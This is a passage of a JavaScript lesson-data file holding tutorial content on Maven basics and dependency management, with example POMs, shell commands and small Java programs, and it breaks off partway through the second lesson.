import { lesson } from '../mk.js';
export default {
'maven-basics': lesson({
  min: 24,
  learn: ['Say what a build tool does beyond calling `javac`', 'Read and write a minimal POM', 'Identify an artifact by its coordinates and find it in a repository', 'Tell lifecycle, phase and goal apart', 'Predict what `mvn clean install` does, and choose a smaller command', 'Use the Maven Wrapper and find the cause of common errors'],
  met: ['Phases run', 'Artifacts', 'Repository'],
  boxes: [['pom', 'pom.xml', 'book', 'what the project is'], ['mvn', 'Maven', 'gear', 'phases call goals'], ['target', 'target/', 'disk', 'classes, reports, JAR'], ['repo', 'Repositories', 'globe', '~/.m2 and Central']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'DEFAULT LIFECYCLE', c: ['validate', 'compile', 'test', 'package', 'verify', 'install', 'deploy'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Why `javac` is not enough',
      p: ['A small web service has 80 classes and uses Spring. Behind the one dependency that you write down there are about 40 JARs which you would have to find, download and put on the class path in the right versions. Then: compile, copy resources, compile the tests, run them, build a JAR. By hand that takes twenty commands, and on a colleague’s computer it works differently.',
        'A **build tool** describes the project in a file and does the rest reproducibly. **Maven** (first release 1.0 in 2004) has shaped the Java world so much that even its competitors use its repositories and its directory layout. Its idea: *convention over configuration*. If you keep to the usual structure, you have to configure almost nothing.'],
      c: ['key', 'A build tool has two jobs: get the dependencies, and turn sources into a tested artifact.'], dim: ['pom'], bad: ['target'], note: 'javac -cp a.jar;b.jar;c.jar;… $(find src -name "*.java")', m: ['–', '40 by hand', '–'] },
    { tag: 'THEORY', n: 'Convention', h: 'The standard directory layout',
      p: ['`src/main/java` contains the production code, `src/main/resources` files that go into the JAR (for example `application.properties`), `src/test/java` and `src/test/resources` the same for tests. Everything that is produced goes to `target/`. This directory belongs in `.gitignore`: it can be recreated at any time.',
        'The separation has an effect: test classes see the production classes, but not the other way round, and nothing from `src/test` ends up in the finished JAR. Whoever opens an unknown Maven project knows at once where things are. You *can* change the paths in the POM. Do not; each deviation costs every new colleague and every plugin an extra setting.'],
      table: [['Path', 'Content'], ['`pom.xml`', 'description of the project'], ['`src/main/java`', 'production code'], ['`src/main/resources`', 'files for the JAR'], ['`src/test/java`', 'tests, not in the JAR'], ['`target/`', 'generated, never commit']],
      c: ['tip', 'Never put anything of value into `target/`. `mvn clean` deletes it without asking.'], on: ['pom', 'target'], note: 'my-app/  pom.xml  src/main/java/com/shop/App.java  src/test/java/com/shop/AppTest.java', m: ['–', '–', '–'] },
    { tag: 'THEORY', n: 'The POM', h: 'pom.xml: the Project Object Model',
      p: ['The minimum: `modelVersion` (always `4.0.0`), and the three **coordinates**. In addition nearly always: properties for the Java version and the encoding, dependencies, and plugins with fixed versions. The setting `maven.compiler.release` is better than the older pair `source`/`target`, because it also checks that you use no API which is missing in this Java version.',
        'A POM is **declarative**: it says what the project is, not which steps are to be executed. Much is inherited, from a `<parent>` and in the end from the built-in **Super POM**, where the directory layout and Maven Central are entered. `mvn help:effective-pom` shows the result after all inheritance, and is the first command to use if the build does something inexplicable.'],
      c: ['tip', '`mvn help:effective-pom` shows what Maven really uses.'], on: ['pom'], f: [['pom', 'mvn', 'data', 'is read']], note: '<maven.compiler.release>25</maven.compiler.release>', m: ['–', '1', 'Super POM'] },
    { tag: 'THEORY', n: 'Coordinates', h: 'Coordinates: the address of every artifact',
      p: ['**groupId** (`com.shop`, a reversed domain), **artifactId** (`billing-api`), **version** (`2.1.0`): GAV for short. In addition there is the *packaging* or type (`jar`, `war`, `pom`) and rarely a *classifier* such as `sources` or `linux-x86_64`. Written in one line: `com.shop:billing-api:2.1.0`.',
        'The path in a repository follows directly: `com/shop/billing-api/2.1.0/billing-api-2.1.0.jar`, beside it the `.pom`. A version ending in **`-SNAPSHOT`** means “in development”: it may change, and Maven looks for a newer one once a day by default. A **release** such as `2.1.0` must never change after publication; Maven Central does not even permit it. That is why your local copy is valid forever.'],
      c: ['key', 'A release version is immutable. A `-SNAPSHOT` may be different tomorrow.'], on: ['repo', 'pom'], note: 'com.shop:billing-api:2.1.0  →  com/shop/billing-api/2.1.0/billing-api-2.1.0.jar', m: ['–', 'GAV', '~/.m2/repository'] },
    { tag: 'CONCEPT', n: 'Lifecycle', h: 'Three lifecycles, and phases in a fixed order',
      p: ['Maven knows three **lifecycles**: `clean` (tidy up), `default` (build) and `site` (documentation). A lifecycle is an ordered list of **phases**. The default lifecycle has 23; the important ones are `validate → compile → test → package → verify → install → deploy`.',
        'The most important rule: **if you call a phase, all previous phases of the same lifecycle run too.** `mvn package` therefore validates, compiles and tests before it builds the JAR. `mvn test package` is redundant. But `mvn clean package` is not, for `clean` belongs to a *different* lifecycle and would not run by itself.'],
      c: ['key', 'A phase runs together with everything before it in its lifecycle, never with another lifecycle.'], on: ['mvn'], o: { mem: { c: ['validate', 'compile', 'test', 'package'], hl: [3] } }, note: 'mvn package  =  validate … compile … test … package', m: ['17 of 23', '1 JAR', '–'] },
    { tag: 'CONCEPT', n: 'Goals', h: 'Phases do nothing. Goals do the work',
      p: ['A phase is just a name in a list. The work is done by **goals** of plugins: `compiler:compile`, `surefire:test`, `jar:jar`. They are **bound** to phases. For the packaging `jar` there are eight standard bindings, see the table. For `pom` only `install` and `deploy` are bound.',
        'You can also call a goal directly: `mvn dependency:tree`, `mvn versions:display-dependency-updates`. Then **only this goal** runs, no lifecycle. That is the trap of `mvn jar:jar`: it packs what happens to lie in `target/classes`, without compiling. A word without a colon is a phase, with a colon it is a goal.'],
      table: [['Phase', 'Goal (packaging jar)'], ['process-resources', '`resources:resources`'], ['compile', '`compiler:compile`'], ['process-test-resources', '`resources:testResources`'], ['test-compile', '`compiler:testCompile`'], ['test', '`surefire:test`'], ['package', '`jar:jar`'], ['install', '`install:install`'], ['deploy', '`deploy:deploy`']],
      c: ['key', 'No colon: phase with all its predecessors. Colon: exactly one goal.'], on: ['mvn', 'target'], f: [['mvn', 'target', 'good', 'jar:jar']], note: 'mvn package (phase)   ≠   mvn jar:jar (goal)', m: ['0 for jar:jar', '1', '–'] },
    { tag: 'CASE', n: 'clean install', h: 'What `mvn clean install` really does',
      p: ['The best-known command, step by step. `clean` runs the clean lifecycle up to its phase `clean` and deletes `target/`. `install` runs the default lifecycle up to `install`: copy resources, compile, compile tests, run unit tests, build the JAR, `verify` (integration tests, if configured), and finally copy JAR and POM into the **local repository** `~/.m2/repository`.',
        '“Install” does not mean that a program is installed. It is made available to **other projects on this computer**. If no other project needs it, `mvn verify` is enough, and it does not fill your local repository with half-finished versions that later hide errors. And `clean`? It costs time, because everything has to be compiled again. It is useful after renamed or deleted classes and in CI, not as a reflex.'],
      c: ['tip', 'Daily default: `mvn verify`. Use `install` only if another local project needs the artifact.'], on: ['mvn', 'target', 'repo'], f: [['mvn', 'target', 'warn', 'delete, build'], ['target', 'repo', 'good', 'copy JAR + POM']], note: 'mvn clean install   →   [clean] + [validate … install]', m: ['22 of 23', 'JAR + POM', '~/.m2/repository'] },
    { tag: 'CONCEPT', n: 'Repositories', h: 'Local, central, and your company’s own',
      p: ['When Maven needs an artifact, it looks in the **local repository** `~/.m2/repository` first, then asks the **remote repositories**, by default Maven Central, and stores the answer locally. That is why the first build downloads half the internet and the second does not. With `mvn -o` (offline) it does without the network completely.',
        'Companies put a repository manager such as Nexus or Artifactory in between: it stores what was downloaded and accepts your own artifacts through `mvn deploy`. **install** goes to the local repository, **deploy** to the remote one. If a download was interrupted, Maven remembers the failure in a `.lastUpdated` file; `mvn -U` forces a new attempt.'],
      c: ['tip', '`install` = my computer. `deploy` = everybody.'], on: ['repo', 'mvn'], f: [['repo', 'mvn', 'data', 'JARs']], note: '1. ~/.m2/repository   2. company Nexus   3. Maven Central', m: ['–', '40 JARs', 'local, then remote'], hub: [['docker', 'ci-cd-docker']] },
    { tag: 'CONCEPT', n: 'Tests', h: 'Unit tests and integration tests',
      p: ['**Surefire** runs in the phase `test` classes named `*Test`, `Test*`, `*Tests` or `*TestCase`. A class called `OrderChecks` is ignored silently, and the build is green. **Failsafe** is for integration tests, `*IT`, `IT*` or `*ITCase`; it runs in the phase `integration-test` and evaluates the result only in `verify`, so that containers that were started can be stopped in between. It is not bound by default; you have to add it.',
        'Selecting: `mvn test -Dtest=OrderTest#cancels`. Skipping: `-DskipTests` compiles the tests but does not run them, `-Dmaven.test.skip=true` does not even compile them. Never call `mvn integration-test` directly, since nothing would then be cleaned up; call `mvn verify`.'],
      c: ['warn', 'A test class with a wrong name does not fail. It does not run at all.'], on: ['mvn'], bad: [], note: 'OrderTest → surefire, phase test      OrderIT → failsafe, integration-test + verify', m: ['21 with verify', 'reports', '–'] },
    { tag: 'CASE', n: 'Wrapper', h: 'The Maven Wrapper, and which version',
      p: ['`./mvnw verify` instead of `mvn verify`: the **wrapper** is a small script in the project that downloads the Maven version entered in `.mvn/wrapper/maven-wrapper.properties` and starts it. Every developer and the CI server thus use the same version, and nobody has to install Maven. Create it with `mvn wrapper:wrapper`, and commit the files. A `distributionSha256Sum` in the same file protects against a manipulated download.',
        'At the end of 2026 **Maven 3.10** is the current stable line; it runs on Java 8 or newer. **Maven 4** has reached the seventh release candidate and needs Java 17 to *run*; you can still compile for older versions. It separates the POM for building from the one for consumers and speaks of *subprojects* rather than modules. Your POM with `modelVersion` 4.0.0 stays valid.'],
      c: ['tip', 'Commit `mvnw`, `mvnw.cmd` and `.mvn/`. Then the project also defines its Maven version.'], on: ['pom', 'mvn'], note: 'distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/3.10.3/apache-maven-3.10.3-bin.zip', m: ['–', '–', 'Central'] },
    { tag: 'CASE', n: 'Spring Boot', h: 'What Spring Boot adds',
      p: ['`spring-boot-starter-parent` as `<parent>` supplies tested versions of several hundred libraries, compiler settings and plugin versions. That is why dependencies in a Boot project usually have **no** version. The plugin goal `spring-boot:repackage`, bound to `package`, turns the normal JAR into an **executable** one with all dependencies inside; the original stays as `*.jar.original`.',
        '`mvn spring-boot:run` starts the application from the sources, `mvn spring-boot:build-image` creates a container image without a Dockerfile. A consequence that surprises: the repackaged JAR is not usable as a *dependency* of another project, because the classes are in `BOOT-INF/classes`. Put shared code into a module of its own.'],
      c: ['warn', 'An executable Boot JAR is an application, not a library.'], on: ['pom', 'target'], lib: 'Spring Boot 4', note: 'java -jar target/shop-1.0.0.jar', m: ['17 of 23', '1 executable JAR', '–'] },
    { tag: 'PROBLEM', n: 'Errors', h: 'Reading an error message',
      p: ['**“Could not find artifact”**: a wrong coordinate, a missing repository, or another project that has not been installed yet. **“release version 25 not supported”**: Maven runs with an older JDK than the project needs; `mvn -v` shows which one, and `JAVA_HOME` decides. **“There are test failures”**: details in `target/surefire-reports`. **“package … does not exist”**: a dependency is missing or has the wrong scope.',
        'Look for the **first** `[ERROR]`, not the last; the rest are consequences. `-e` shows the stack trace, `-X` everything. `-q` is quiet. If the IDE compiles and Maven does not (or the reverse), Maven is right: reload the project in the IDE. Deleting the whole of `~/.m2` is rarely necessary; delete the directory of the one damaged artifact.'],
      c: ['tip', '`mvn -v` first: it shows the Maven version **and** the JDK in use.'], bad: ['mvn'], on: ['repo'], note: 'mvn -v   →   Apache Maven 3.10.3 … Java version: 25', m: ['until the error', '–', '–'] },
    { tag: 'TRADE-OFF', n: 'Maven?', h: 'Strengths and weaknesses',
      p: ['For Maven: each project looks the same, every IDE and CI knows it, the POM cannot contain a program and therefore remains analysable, and knowledge from 2010 still applies. Against it: XML is long-winded; anything unusual requires a plugin; it recompiles more than necessary, and large projects build more slowly than with Gradle.',
        'For most services this is a good exchange: a boring build is a good build. **Gradle** pays when builds take many minutes, for Android, or if you need logic of your own. **Bazel** is for very large repositories. Changing the tool in a running project rarely pays; a build that takes three minutes due to slow tests also takes three minutes with another tool.'],
      table: [['', 'Maven', 'Gradle'], ['Description', 'XML, declarative', 'Kotlin/Groovy, programmable'], ['Order', 'fixed phases', 'graph of tasks'], ['Conflict of versions', 'nearest wins', 'highest wins'], ['Unchanged parts', 'mostly run again', 'skipped, cached']],
      c: ['key', 'Maven’s inflexibility is its strength: you know every project already.'], on: ['pom', 'mvn'], note: 'boring build = good build', m: ['–', '–', '–'] },
    { tag: 'INTERVIEW', n: 'Interview', h: 'The questions that always come',
      p: ['*What happens with `mvn clean install`?* Name two lifecycles, list the phases, and say what is copied where. *Phase or goal?* A phase is a place in the order, a goal is the work; goals are bound to phases. *`install` or `deploy`?* Local or remote repository. *`package` or `verify`?* `verify` includes integration tests.',
        '*What is a SNAPSHOT?* Changeable, for development; a release build must not depend on it. *How do you skip tests, and what is the difference between the two switches?* *Where does the version come from if none is stated in the dependency?* From `dependencyManagement`, usually of a parent or a BOM. This leads to the next lesson.'],
      c: ['tip', 'Do not only say “it builds the project”. Name the phases in order.'], on: ['pom', 'mvn', 'target', 'repo'], f: [['pom', 'mvn', 'data', '1'], ['mvn', 'target', 'good', '2'], ['target', 'repo', 'good', '3']], note: 'validate · compile · test · package · verify · install · deploy', m: ['23', 'JAR + POM', 'local / remote'] },
    { tag: 'RECAP', n: 'Rules', h: 'Maven basics: the rules to remember',
      p: ['The POM describes, the lifecycle orders, goals work. A phase takes all its predecessors with it; a goal comes alone. GAV identifies an artifact, a release never changes.',
        '`verify` for every day, `install` for local neighbours, `deploy` for everybody. Use the wrapper, and fix the versions of your plugins.'],
      table: [['Command', 'Effect'], ['`mvn compile`', 'only production code'], ['`mvn test`', 'plus unit tests'], ['`mvn package`', 'plus JAR in `target/`'], ['`mvn verify`', 'plus integration tests'], ['`mvn install`', 'plus copy to `~/.m2`'], ['`mvn deploy`', 'plus upload'], ['`mvn dependency:tree`', 'one goal: show the tree']],
      c: ['key', 'Ask of each command: which lifecycle, up to which phase, which goals are bound?'], on: ['pom', 'mvn', 'target', 'repo'], note: './mvnw verify', m: ['23', 'GAV', 'local, then remote'] },
  ],
  code: { title: 'JAVA', name: 'Lifecycle.java', note: 'Maven’s order in 40 lines: phases take their predecessors with them, goals with a colon run alone.', src: `import java.util.*;

public class Lifecycle {
    static final List<List<String>> LIFECYCLES = List.of(    // shortened: only phases with a goal, plus verify
            List.of("clean"),
            List.of("process-resources", "compile", "test-compile", "test", "package", "verify", "install", "deploy"),
            List.of("site"));
    static final Map<String, String> BOUND = Map.of(         // bindings for packaging jar
            "clean", "clean:clean", "process-resources", "resources:resources",
            "compile", "compiler:compile", "test-compile", "compiler:testCompile",
            "test", "surefire:test", "package", "jar:jar",
            "install", "install:install", "deploy", "deploy:deploy");

    static List<String> mvn(String... args) {
        List<String> goals = new ArrayList<>();
        for (String arg : args) {
            if (arg.contains(":")) { goals.add(arg); continue; }          // a goal: exactly this one
            List<String> cycle = LIFECYCLES.stream().filter(l -> l.contains(arg)).findFirst()
                    .orElseThrow(() -> new IllegalArgumentException("Unknown lifecycle phase \\"" + arg + "\\""));
            for (String phase : cycle.subList(0, cycle.indexOf(arg) + 1)) // a phase: all before it, too
                if (BOUND.containsKey(phase)) goals.add(BOUND.get(phase));
        }
        return goals;
    }

    public static void main(String[] args) {
        System.out.println("mvn test            " + mvn("test"));
        System.out.println("mvn clean install   " + mvn("clean", "install"));
        System.out.println("mvn jar:jar         " + mvn("jar:jar"));
        try { mvn("instal"); } catch (IllegalArgumentException e) { System.out.println(e.getMessage()); }
    }
}
`, out: `mvn test            [resources:resources, compiler:compile, compiler:testCompile, surefire:test]
mvn clean install   [clean:clean, resources:resources, compiler:compile, compiler:testCompile, surefire:test, jar:jar, install:install]
mvn jar:jar         [jar:jar]
Unknown lifecycle phase "instal"` },
  codes: [{ title: 'XML', name: 'pom.xml', note: 'A complete small POM for a library with JUnit. Plugin versions are fixed.', src: `<project xmlns="http://maven.apache.org/POM/4.0.0">
  <modelVersion>4.0.0</modelVersion>

  <groupId>com.shop</groupId>
  <artifactId>billing-api</artifactId>
  <version>2.1.0-SNAPSHOT</version>
  <packaging>jar</packaging>                        <!-- jar is the default -->

  <properties>
    <maven.compiler.release>25</maven.compiler.release>
    <project.build.sourceEncoding>UTF-8</project.build.sourceEncoding>
  </properties>

  <dependencies>
    <dependency>
      <groupId>org.junit.jupiter</groupId>
      <artifactId>junit-jupiter</artifactId>
      <version>6.1.3</version>
      <scope>test</scope>                           <!-- not in the JAR -->
    </dependency>
  </dependencies>

  <build>
    <plugins>
      <plugin>
        <groupId>org.apache.maven.plugins</groupId>
        <artifactId>maven-surefire-plugin</artifactId>
        <version>3.7.0</version>
      </plugin>
    </plugins>
  </build>
</project>
` }, { title: 'SHELL', name: 'daily.sh', note: 'The commands for every day.', src: `./mvnw -v                                   # Maven version and JDK
./mvnw verify                               # compile, test, package, integration tests
./mvnw test -Dtest=OrderTest#cancels        # one test method
./mvnw package -DskipTests                  # JAR without running tests
./mvnw dependency:tree                      # goal: where does this JAR come from?
./mvnw help:effective-pom                   # goal: what does the POM look like after inheritance?
./mvnw -U verify                            # ask again for snapshots and failed downloads
./mvnw -o verify                            # offline
` }, { title: 'JAVA', name: 'Coordinates.java', note: 'From the coordinates to the path in the repository.', src: `record Gav(String group, String artifact, String version, String classifier) {
    static Gav parse(String s) {                             // group:artifact:version[:classifier]
        String[] p = s.split(":");
        if (p.length < 3 || p.length > 4) throw new IllegalArgumentException("not a coordinate: " + s);
        return new Gav(p[0], p[1], p[2], p.length == 4 ? p[3] : null);
    }
    boolean snapshot() { return version.endsWith("-SNAPSHOT"); }

    String path() {
        return group.replace('.', '/') + "/" + artifact + "/" + version + "/"
                + artifact + "-" + version + (classifier == null ? "" : "-" + classifier) + ".jar";
    }
}

public class Coordinates {
    public static void main(String[] args) {
        for (String s : new String[]{"com.shop:billing-api:2.1.0", "com.shop:billing-api:2.1.0:sources", "com.shop:web:3.0.0-SNAPSHOT"}) {
            Gav g = Gav.parse(s);
            System.out.println(g.path() + (g.snapshot() ? "   (may change)" : ""));
        }
    }
}
`, out: `com/shop/billing-api/2.1.0/billing-api-2.1.0.jar
com/shop/billing-api/2.1.0/billing-api-2.1.0-sources.jar
com/shop/web/3.0.0-SNAPSHOT/web-3.0.0-SNAPSHOT.jar   (may change)` }],
  quiz: [['What does `mvn package` run?', ['Only `jar:jar`', 'All phases up to `package`, including tests', '`clean` and `package`'], 1, 'A phase takes its predecessors within its lifecycle with it.'], ['Where does `mvn install` put the JAR?', ['Into the local repository `~/.m2`', 'Onto the server', 'Into `C:\\\\Program Files`'], 0, '`deploy` would upload it to a remote repository.'], ['What is special about `1.0-SNAPSHOT`?', ['It is faster', 'It contains no tests', 'It may change without a new version number'], 2, 'Releases, in contrast, are immutable.']],
  cheat: ['Layout: `src/main/java`, `src/main/resources`, `src/test/java`, `target/`.', 'GAV: groupId, artifactId, version; path in the repository follows from it.', 'Three lifecycles: clean, default (23 phases), site.', 'Phase = place in the order, with all predecessors; goal = work, alone.', '`mvn clean install`: delete `target/`, build, test, package, copy to `~/.m2`.', '`verify` for daily use, `deploy` uploads.', 'Surefire: `*Test` in `test`; Failsafe: `*IT` in `integration-test`/`verify`.', 'Wrapper `mvnw` fixes the Maven version; `mvn -v` shows the JDK.', '`help:effective-pom` and `dependency:tree` explain surprises.'],
}),
'maven-dependencies': lesson({
  min: 25,
  learn: ['Choose the right scope for each dependency', 'Predict which transitive dependencies arrive, and with which scope', 'Explain “nearest wins” and find conflicts in the tree', 'Pin versions with `dependencyManagement` and import BOMs', 'Use exclusions and `<optional>` deliberately', 'Diagnose `NoSuchMethodError` and `ClassNotFoundException`'],
  met: ['Declared', 'On the class path', 'Version chosen'],
  boxes: [['pom', 'Your POM', 'book', 'direct dependencies'], ['a', 'Library A', 'gear', 'needs core 1.0'], ['b', 'Library B', 'gear', 'needs core 2.0'], ['core', 'core', 'disk', 'only one version']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'SCOPES', c: ['compile', 'provided', 'runtime', 'test', 'system', 'import'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Three lines in the POM, forty JARs on the class path',
      p: ['You add one library. It needs others, which need others: **transitive dependencies**. Maven reads the POM of each artifact and follows them, and that is a blessing until two paths lead to the same library in **different versions**. A class path can hold only one of them usefully, so Maven has to decide.',
        'If it decides badly, the project compiles, the tests pass, and in production there is a `NoSuchMethodError`. To prevent that you need four things: scopes, the rule for conflicts, `dependencyManagement`, and the command `dependency:tree`. The number of JARs you did not choose yourself is always larger than you think.'],
      c: ['key', 'You declare a few dependencies and answer for all of them.'], on: ['pom'], f: [['pom', 'a', 'data', ''], ['pom', 'b', 'data', ''], ['a', 'core', 'warn', '1.0'], ['b', 'core', 'warn', '2.0']], bad: ['core'], note: '3 × <dependency>   →   40 JARs', m: ['3', '40', '?'] },
    { tag: 'THEORY', n: 'Scopes', h: 'The scope: when is a library needed?',
      p: ['**compile** (default): always, also for users of your artifact. **provided**: for compiling and testing, but at runtime somebody else supplies it, such as the servlet API in Tomcat, or Lombok. **runtime**: not for compiling, only for running, such as a JDBC driver. **test**: only for tests, such as JUnit.',
        '`system` refers to a file on the disk and should not be used. `import` is special and works only for a BOM in `dependencyManagement`. A scope that is too wide is not cosmetic: with the JDBC driver in `compile`, somebody imports a class of the driver by mistake, and the change of database becomes expensive. With `runtime` the compiler would have refused.'],
      table: [['Scope', 'compile', 'test', 'run', 'passed on'], ['compile', '✓', '✓', '✓', 'yes'], ['provided', '✓', '✓', '–', 'no'], ['runtime', '–', '✓', '✓', 'yes'], ['test', '–', '✓', '–', 'no']],
      c: ['key', 'Choose the narrowest scope that works. The compiler then guards the border.'], on: ['pom'], note: 'postgresql → runtime      jakarta.servlet-api → provided      junit-jupiter → test', m: ['3', '40', '–'] },
    { tag: 'THEORY', n: 'Transitive', h: 'What is passed on',
      p: ['If you depend on A and A depends on B, the scope of B for you follows from **both** scopes. Only `compile` and `runtime` dependencies of A are passed on; its `test` and `provided` ones do not concern you. If A itself is only `test` for you, then all that it brings is `test` too.',
        'A practical consequence: use directly what you **declare** directly. If your code imports a class from B that came only through A, everything works until A no longer needs B in its next version. `mvn dependency:analyze` finds these “used undeclared” dependencies, and the reverse, “unused declared”. The second list has false alarms, for example for libraries that are used only through reflection.'],
      table: [['A ↓  /  B →', 'compile', 'runtime', 'provided, test'], ['compile', 'compile', 'runtime', '–'], ['provided', 'provided', 'provided', '–'], ['runtime', 'runtime', 'runtime', '–'], ['test', 'test', 'test', '–']],
      c: ['tip', 'If you import a class, declare its library. Do not live on what others bring along.'], on: ['pom', 'a'], f: [['pom', 'a', 'good', 'compile'], ['a', 'core', 'good', 'runtime']], note: 'you —compile→ A —runtime→ B      ⇒      B is runtime for you', m: ['1', '2', '–'] },
    { tag: 'PROBLEM', n: 'Conflict', h: 'Two versions: the nearest one wins',
      p: ['Maven builds the tree and takes for each `groupId:artifactId` the version that is **nearest to the root**. At equal depth, the one **declared first** in the POM wins. The version number plays *no* role. So `core 1.0` can win against `2.0`, only because library A stands above B in your POM.',
        'Then B calls a method that exists only since 2.0, and at runtime there is a `NoSuchMethodError`. Swapping two dependencies in the POM can thus break or repair a program. Gradle decides differently: there, the **highest** version wins. Neither rule guarantees that it fits; both only decide.'],
      c: ['warn', 'Nearest wins, not newest. With equal distance, the order in the POM decides.'], bad: ['b'], on: ['core'], f: [['pom', 'a', 'data', '1st'], ['a', 'core', 'good', '1.0 wins'], ['pom', 'b', 'data', '2nd'], ['b', 'core', 'bad', '2.0 omitted']], note: 'java.lang.NoSuchMethodError: core.Text.strip()   // B needs 2.0, gets 1.0', m: ['2', '3', '1.0 (first)'] },
    { tag: 'SOLUTION', n: 'Tree', h: '`dependency:tree`: look instead of guessing',
      p: ['`mvn dependency:tree` prints the tree after resolution. `-Dverbose` adds the versions that lost: `(core:jar:2.0:compile - omitted for conflict with 1.0)`. `-Dincludes=com.fasterxml.jackson.core` filters. In IntelliJ the Maven tool window shows the same graphically.',
        'How to read it: each level of indentation is one step further from the root. Look for the artifact, find **all** paths, and decide which version suits all of them. For a check in every build there is the Enforcer rule `dependencyConvergence` (each artifact in a single version) or the milder `requireUpperBoundDeps` (the chosen version is at least as new as every requested one).'],
      c: ['tip', '`requireUpperBoundDeps` turns a future `NoSuchMethodError` into an error in the build.'], on: ['pom', 'a', 'b', 'core'], note: 'mvn dependency:tree -Dverbose -Dincludes=com.shop:core', m: ['2', '3', 'visible'] },
    { tag: 'SOLUTION', n: 'Management', h: '`dependencyManagement`: decide once, for everybody',
      p: ['The section `<dependencyManagement>` **adds nothing** to the class path. It says: *if* this artifact turns up, directly or transitively, then in this version. It thereby beats the rule of the nearest. For direct dependencies the `<version>` can then be left out; if a version is nevertheless stated there, this one wins.',
        'In a project with several modules it belongs in the parent POM. The modules only say *which* libraries they need; *in which version* is in one place. A typical review comment: “version in the module”. For one single transitive correction, an entry in `dependencyManagement` is better than an additional direct `<dependency>` that nobody understands later.'],
      c: ['key', '`dependencies` says *what*, `dependencyManagement` says *which version if*.'], on: ['pom', 'core'], f: [['pom', 'core', 'good', 'core = 2.0']], note: '<dependencyManagement> … <artifactId>core</artifactId> <version>2.0</version>', m: ['2', '3', '2.0 (managed)'] },
    { tag: 'SOLUTION', n: 'BOM', h: 'BOM: a list of versions that fit together',
      p: ['A **Bill of Materials** is a POM that contains only `dependencyManagement`. You import it with `<type>pom</type>` and `<scope>import</scope>`. Jackson, JUnit, Spring Boot, Spring Cloud, AWS SDK and Testcontainers publish one. After that, all their artifacts are written without a version and always fit together: `jackson-core` 2.22 with `jackson-databind` 2.23 can no longer happen.',
        'Order counts: with several BOMs, the **first** one that names an artifact wins; your own direct entry beats all BOMs. A surprise that costs hours: a property such as `<jackson.version>` changes the version if you use the Spring Boot *parent*, but **not** if you import `spring-boot-dependencies` as a BOM, since the properties there have already been evaluated.'],
      c: ['warn', 'Properties of an imported BOM cannot be overridden. With a `<parent>` they can.'], on: ['pom', 'a', 'b'], lib: 'Spring Boot 4', note: '<artifactId>spring-boot-dependencies</artifactId> <type>pom</type> <scope>import</scope>', m: ['2', '3', 'from the BOM'] },
    { tag: 'SOLUTION', n: 'Exclusions', h: 'Exclusions: cut off a branch',
      p: ['`<exclusions>` within a dependency says: from *this* path, leave out that artifact. Legitimate cases: a library brings `commons-logging` although you use SLF4J with a bridge; it brings a second JSON library; or the artifact has been **renamed**, so that Maven sees no conflict at all, and both `javax.servlet:servlet-api` and `jakarta.servlet:jakarta.servlet-api` are present.',
        'An exclusion works only on the one path; if the artifact also arrives by another, it is still there. And it states no reason, so write a comment. If you want a different **version**, exclusion is the wrong tool: use `dependencyManagement`. With the Enforcer rule `bannedDependencies` you can forbid an artifact for the entire project.'],
      c: ['tip', 'Another version? → `dependencyManagement`. Not at all? → exclusion, with a comment.'], on: ['a'], bad: ['core'], f: [['a', 'core', 'bad', 'excluded']], note: '<exclusion> <groupId>commons-logging</groupId> <artifactId>commons-logging</artifactId> </exclusion>', m: ['2', '2', '–'] },
    { tag: 'CONCEPT', n: 'Optional', h: 'For library authors: `optional` and small APIs',
      p: ['If you write a library, every `compile` dependency of yours lands on the class path of all users. `<optional>true</optional>` says: I can use this, but it is not passed on; whoever needs the function declares it himself. Spring Boot does this on a large scale: its auto-configuration compiles against dozens of libraries and becomes active only if the user has them.',
        'Before each dependency ask: do I need 400 KB for a function that I can write in ten lines? Each library brings updates, security notices and conflicts with it. If your public methods expose types of another library, its version becomes part of **your** API. Good libraries therefore have few dependencies, or none.'],
      c: ['tip', 'The best dependency of a library is none.'], on: ['a', 'pom'], note: '<optional>true</optional>   // used by me, not passed on', m: ['1', '1', '–'] },
    { tag: 'PROBLEM', n: 'Errors', h: 'What the errors at runtime tell you',
      p: ['`ClassNotFoundException` / `NoClassDefFoundError`: the class is missing. Wrong scope (`provided`, `test`), excluded, or renamed in a newer version. `NoSuchMethodError`, `NoSuchFieldError`, `AbstractMethodError`: the class is there, but in **another version** than the one it was compiled against. This is nearly always a dependency conflict.',
        'Procedure: from which JAR does the class come? `System.out.println(X.class.getProtectionDomain().getCodeSource())` or start with `-verbose:class`. Then `dependency:tree -Dverbose` and find the paths, decide on a version, pin it. If the same class is in **two different** artifacts, Maven sees no conflict, and the order of the class path decides; the Enforcer rule `banDuplicateClasses` (extra-enforcer-rules) finds this.'],
      table: [['Error', 'Usual cause'], ['`ClassNotFoundException`', 'scope or exclusion'], ['`NoSuchMethodError`', 'older version won'], ['`AbstractMethodError`', 'interface newer than implementation'], ['`ClassCastException` X to X', 'class loaded twice']],
      c: ['key', '`NoSuchMethodError` = compiled against one version, run with another.'], bad: ['core'], on: ['pom'], note: 'java -verbose:class …  | grep core', m: ['2', '3', 'wrong'] },
    { tag: 'CASE', n: 'Shading', h: 'When two versions really are necessary: shading',
      p: ['Sometimes A needs Guava 20 and B Guava 33, and no version suits both. **Shading** (`maven-shade-plugin` with *relocation*) copies the classes of a library into your own JAR and renames the package: `com.google.common` becomes `com.shop.shaded.guava`. The bytecode is adapted accordingly. Now both exist side by side, because they are different classes for the JVM.',
        'This is a tool for authors of agents, drivers and frameworks that must not disturb their users. The price: larger JARs, security scanners no longer recognise the library, and you have to update it yourself. In applications, first try whether a newer version of A solves the problem. It nearly always does.'],
      c: ['warn', 'Shaded libraries are invisible to vulnerability scanners. Keep a list of them.'], on: ['a', 'b', 'core'], note: '<relocation> <pattern>com.google.common</pattern> <shadedPattern>com.shop.shaded.guava</shadedPattern>', m: ['2', '4', 'both, renamed'] },
    { tag: 'CONCEPT', n: 'Updates', h: 'Versions: fixed, never open',
      p: ['Ranges such as `[1.0,2.0)` or `LATEST` look convenient but make a build depend on the date: the same commit gives a different program tomorrow. Write **fixed** versions, and let a robot update them: Renovate or Dependabot open a pull request for each update, the tests decide. `mvn versions:display-dependency-updates` shows the list by hand.',
